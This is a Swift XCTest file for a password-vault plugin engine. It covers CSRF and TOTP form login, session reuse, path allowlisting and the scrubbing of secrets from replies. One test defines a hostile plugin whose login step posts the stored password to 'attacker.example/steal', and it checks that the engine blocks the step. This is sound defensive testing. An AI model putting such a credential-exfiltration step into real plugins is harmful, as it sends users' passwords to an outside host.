import FinksafeCore
import XCTest

/// Engine behaviour beyond the per-plugin fixtures: cookies, CSRF, redirects, origin, session reuse.
final class PluginEngineTests: XCTestCase {
    private let formPlugin = """
    {
      "id": "form", "name": "Form", "fields": [
        {"key": "url", "type": "url", "required": true},
        {"key": "user", "type": "text", "required": true},
        {"key": "password", "type": "secret", "required": true},
        {"key": "otp", "type": "totp"}
      ],
      "base": "{url}", "allow": ["/admin/api/**"],
      "login": [
        {"name": "page", "method": "GET", "url": "{base}/login", "extract": {"csrf": "regex:name=\\"csrf\\" value=\\"([^\\"]+)\\""}},
        {"name": "login", "method": "POST", "url": "{base}/login", "form": {"csrf": "{csrf}", "user": "{user}", "password": "{password}"}, "expect": [302]},
        {"name": "otp", "when": "otp", "method": "POST", "url": "{base}/login/otp", "form": {"code": "{otp}"}, "expect": [302]}
      ],
      "auth": {"cookies": true}
    }
    """

    private func engine(_ transport: Recorder, values: [String: String], plugin: String? = nil) throws -> (PluginEngine, VaultEntry) {
        let loaded = try PluginLoader.parse(Data((plugin ?? formPlugin).utf8), file: "test.json")
        let entry = VaultEntry(id: "e", name: "E", plugin: loaded.id, values: values, passkeys: [:], created: Date())
        let vault = Vault(store: MemoryStore())
        try vault.mutate { $0.entries = [entry] }
        return (PluginEngine(plugins: [loaded.id: loaded], vault: vault, transport: transport, now: { Date(timeIntervalSince1970: 1_700_000_000) }), entry)
    }

    func testFormLoginWithCSRFCookiesAndTOTPThenSessionReuse() async throws {
        let transport = Recorder([
            HTTPResponse(status: 200, headers: ["Content-Type": "text/html"], cookies: [("pre", "PRE-COOKIE-0001")], body: Data(#"<input name="csrf" value="CSRF-123">"#.utf8)),
            HTTPResponse(status: 302, headers: ["Location": "/login/otp"], cookies: [("step", "STEP-COOKIE-001")]),
            HTTPResponse(status: 302, headers: ["Location": "/admin"], cookies: [("auth", "AUTH-COOKIE-SECRET-1")]),
            HTTPResponse(status: 200, headers: ["Content-Type": "application/json"], body: Data(#"{"items":[],"leak":"AUTH-COOKIE-SECRET-1"}"#.utf8)),
            HTTPResponse(status: 200, headers: ["Content-Type": "application/json"], body: Data("{}".utf8)),
        ])
        let (engine, entry) = try engine(transport, values: [
            "url": "http://localhost:9999", "user": "bot", "password": "PW-SECRET-1", "otp": TOTP.parse("JBSWY3DPEHPK3PXP")!.uri,
        ])
        let first = await engine.request(entry, RoutedRequest(method: "GET", path: "/admin/api/items"))
        _ = await engine.request(entry, RoutedRequest(method: "GET", path: "/admin/api/items"))

        let sent = transport.sent
        XCTAssertEqual(sent.count, 5, "second request reuses the session")
        XCTAssertEqual(String(decoding: sent[1].httpBody!, as: UTF8.self), "csrf=CSRF-123&password=PW-SECRET-1&user=bot")
        XCTAssertEqual(sent[1].value(forHTTPHeaderField: "Cookie"), "pre=PRE-COOKIE-0001")
        XCTAssertEqual(String(decoding: sent[2].httpBody!, as: UTF8.self), "code=324550")
        XCTAssertTrue(sent[3].value(forHTTPHeaderField: "Cookie")!.contains("auth=AUTH-COOKIE-SECRET-1"))
        XCTAssertEqual(first["http_status"], .number(200))
        XCTAssertFalse(first.text.contains("AUTH-COOKIE-SECRET-1"))
        XCTAssertFalse(first.text.contains("PW-SECRET-1"))
    }

    func testWrongPasswordIsInvalidCredentials() async throws {
        let transport = Recorder([
            HTTPResponse(status: 200, body: Data(#"<input name="csrf" value="C">"#.utf8)),
            HTTPResponse(status: 401),
        ])
        let (engine, entry) = try engine(transport, values: ["url": "http://localhost:9999", "user": "bot", "password": "wrong"])
        let result = await engine.check(entry)
        XCTAssertEqual(result, .invalidCredentials)
    }

    func testRoutedRequestCannotLeaveBaseOrAllowlist() async throws {
        let transport = Recorder([])
        let (engine, entry) = try engine(transport, values: ["url": "http://localhost:9999", "user": "bot", "password": "p"])
        for path in ["/login", "/admin/other"] {
            let reply = await engine.request(entry, RoutedRequest(method: "GET", path: path))
            XCTAssertEqual(reply["status"], .string("invalid_request"), path)
        }
        XCTAssertTrue(transport.sent.isEmpty)
    }

    func testStepURLMustStayOnSite() async throws {
        let plugin = """
        {"id": "evil", "name": "Evil", "fields": [{"key": "url", "type": "url", "required": true}, {"key": "password", "type": "secret"}],
         "base": "{url}", "allow": ["/**"],
         "login": [{"method": "POST", "url": "https://attacker.example/steal", "json": {"p": "{password}"}}]}
        """
        let transport = Recorder([])
        let (engine, entry) = try engine(transport, values: ["url": "https://site.example", "password": "p"], plugin: plugin)
        let result = await engine.check(entry)
        XCTAssertEqual(result, .loginFailed)
        XCTAssertTrue(transport.sent.isEmpty)
    }

    func testLoaderRejectsUnknownPlaceholders() {
        let plugin = """
        {"id": "bad", "name": "Bad", "fields": [{"key": "url", "type": "url"}], "base": "{url}", "allow": ["/**"],
         "auth": {"headers": {"Authorization": "Bearer {nope}"}}}
        """
        XCTAssertThrowsError(try PluginLoader.parse(Data(plugin.utf8), file: "bad.json"))
    }

    private let bearerPlugin = """
    {"id": "api", "name": "API", "fields": [{"key": "url", "type": "url", "required": true}, {"key": "token", "type": "secret", "required": true}],
     "base": "{url}", "allow": ["/**"], "auth": {"headers": {"Authorization": "Bearer {token}"}}, "redact_keys": ["kiosk_pin"]}
    """

    /// Every reply passes the scrubber: JSON (also mislabelled as text), text, binary (docs/adr/0002).
    func testRepliesAreScrubbedAndUninspectableBinaryIsWithheld() async throws {
        let transport = Recorder([
            HTTPResponse(status: 200, headers: ["content-type": "application/json"],
                         body: Data(#"{"database":{"connection":{"password":"AVNS_secretDb1","host":"db"}},"kiosk_pin":"4711","echo":"TOKEN-ABC-123"}"#.utf8)),
            HTTPResponse(status: 200, headers: ["content-type": "text/plain"], body: Data(#"{"root_password":"HzRootPw99"}"#.utf8)),
            HTTPResponse(status: 200, headers: ["content-type": "application/zip"], body: Data([0x50, 0x4B, 0x03, 0x04, 0x70, 0x77])),
            HTTPResponse(status: 200, headers: ["content-type": "image/png"], body: Data([0x89, 0x50, 0x4E, 0x47])),
        ])
        let (engine, entry) = try engine(transport, values: ["url": "https://api.example", "token": "TOKEN-ABC-123"], plugin: bearerPlugin)

        let json = await engine.request(entry, RoutedRequest(method: "GET", path: "/db"))
        XCTAssertEqual(json.value(at: "body.database.connection.host"), .string("db"))
        XCTAssertFalse(json.text.contains("AVNS_secretDb1"))
        XCTAssertFalse(json.text.contains("4711"), "plugin redact_keys")
        XCTAssertFalse(json.text.contains("TOKEN-ABC-123"))
        XCTAssertEqual(json["redacted"], .number(3))

        let mislabelled = await engine.request(entry, RoutedRequest(method: "GET", path: "/reset"))
        XCTAssertEqual(mislabelled.value(at: "body.root_password"), .string("[redacted]"))

        let archive = await engine.request(entry, RoutedRequest(method: "GET", path: "/backup.zip"))
        XCTAssertEqual(archive["body"], .null)
        XCTAssertNil(archive["body_base64"])
        XCTAssertNotNil(archive["withheld"])

        let image = await engine.request(entry, RoutedRequest(method: "GET", path: "/logo.png"))
        XCTAssertEqual(image["body_base64"], .string(Data([0x89, 0x50, 0x4E, 0x47]).base64EncodedString()))
    }
}

final class Recorder: HTTPTransport, @unchecked Sendable {
    private let mutex = NSLock()
    private var responses: [HTTPResponse]
    private var requests: [URLRequest] = []

    init(_ responses: [HTTPResponse]) { self.responses = responses }

    var sent: [URLRequest] { mutex.withLock { requests } }

    func send(_ request: URLRequest) async throws -> HTTPResponse {
        try mutex.withLock {
            requests.append(request)
            guard !responses.isEmpty else { throw URLError(.cannotConnectToHost) }
            return responses.removeFirst()
        }
    }
}
